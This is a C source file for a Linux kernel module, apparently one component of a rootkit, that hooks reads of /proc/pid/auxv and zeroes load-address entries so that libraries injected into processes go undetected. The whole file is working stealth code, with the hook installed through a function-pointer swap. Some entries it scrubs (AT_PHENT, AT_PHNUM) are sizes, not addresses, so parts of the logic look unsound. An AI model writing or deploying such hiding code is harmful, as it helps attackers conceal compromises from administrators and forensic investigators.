// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: /proc/pid/auxv Filtering
 * 
 * CRITICAL LAYER - auxv reveals load addresses and can detect injected
 * libraries. Complete sanitization of AT_BASE and AT_ENTRY required.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/auxvec.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include "singularity_core.h"

// ============================================================================
// Auxiliary Vector Sanitization
// ============================================================================

static ssize_t (*orig_auxv_read)(struct file *file, char __user *buf,
				 size_t count, loff_t *ppos);

static pid_t get_pid_from_auxv(struct file *file)
{
	struct dentry *parent;
	int pid = 0;

	if (!file || !file->f_path.dentry)
		return 0;
	parent = file->f_path.dentry->d_parent;
	if (!parent || !parent->d_name.name)
		return 0;
	if (kstrtoint(parent->d_name.name, 10, &pid) < 0)
		return 0;
	return (pid_t)pid;
}

static ssize_t hooked_auxv_read(struct file *file, char __user *buf,
				size_t count, loff_t *ppos)
{
	ssize_t rc;
	pid_t pid;
	unsigned long *kbuf;
	size_t nwords, i;
	bool modified = false;

	if (!orig_auxv_read)
		return -EINVAL;

	rc = orig_auxv_read(file, buf, count, ppos);
	if (rc <= 0 || (rc % (2 * sizeof(unsigned long))) != 0)
		return rc;

	pid = get_pid_from_auxv(file);
	if (!sg_gate_entry(pid, current->tgid, HK_FLAG_AUXV))
		return rc;

	kbuf = kmalloc(rc, GFP_KERNEL);
	if (!kbuf)
		return rc;

	if (copy_from_user(kbuf, buf, rc)) {
		kfree(kbuf);
		return rc;
	}

	nwords = rc / sizeof(unsigned long);
	for (i = 0; i + 1 < nwords; i += 2) {
		if (kbuf[i] == AT_NULL)
			break;
		if (kbuf[i] == AT_BASE || kbuf[i] == AT_ENTRY) {
			struct sg_entry *e;
			unsigned long irq_flags;

			spin_lock_irqsave(&g_entries_lock, irq_flags);
			list_for_each_entry(e, &g_entries, list) {
				if (e->pid == pid && (e->flags & HK_FLAG_AUXV) &&
				    e->size > 0 && kbuf[i + 1] >= e->base &&
				    kbuf[i + 1] < e->base + e->size) {
					kbuf[i + 1] = 0;
					modified = true;
					break;
				}
			}
			spin_unlock_irqrestore(&g_entries_lock, irq_flags);
		}
		// Also sanitize AT_PHDR, AT_PHENT, AT_PHNUM for loaded library
		if (kbuf[i] == AT_PHDR || kbuf[i] == AT_PHENT || kbuf[i] == AT_PHNUM) {
			struct sg_entry *e;
			unsigned long irq_flags;
			
			spin_lock_irqsave(&g_entries_lock, irq_flags);
			list_for_each_entry(e, &g_entries, list) {
				if (e->pid == pid && (e->flags & HK_FLAG_AUXV) &&
				    e->size > 0 && kbuf[i + 1] >= e->base &&
				    kbuf[i + 1] < e->base + e->size) {
					kbuf[i + 1] = 0;
					modified = true;
					break;
				}
			}
			spin_unlock_irqrestore(&g_entries_lock, irq_flags);
		}
	}

	if (modified) {
		if (copy_to_user(buf, kbuf, rc))
			;
		sg_forensic_log(current->pid, "proc_auxv", "sanitized_auxv", 0);
	}

	kfree(kbuf);
	return rc;
}

int l6_auxv_install(void)
{
	if (!g_syms.auxv_fops)
		return -ENOENT;
	return sg_install_hook("l6_auxv", SG_HOOK_FNPTR,
			       &g_syms.auxv_fops->read, hooked_auxv_read,
			       (void **)&orig_auxv_read);
}

void l6_auxv_uninstall(void)
{
	sg_uninstall_hook("l6_auxv");
}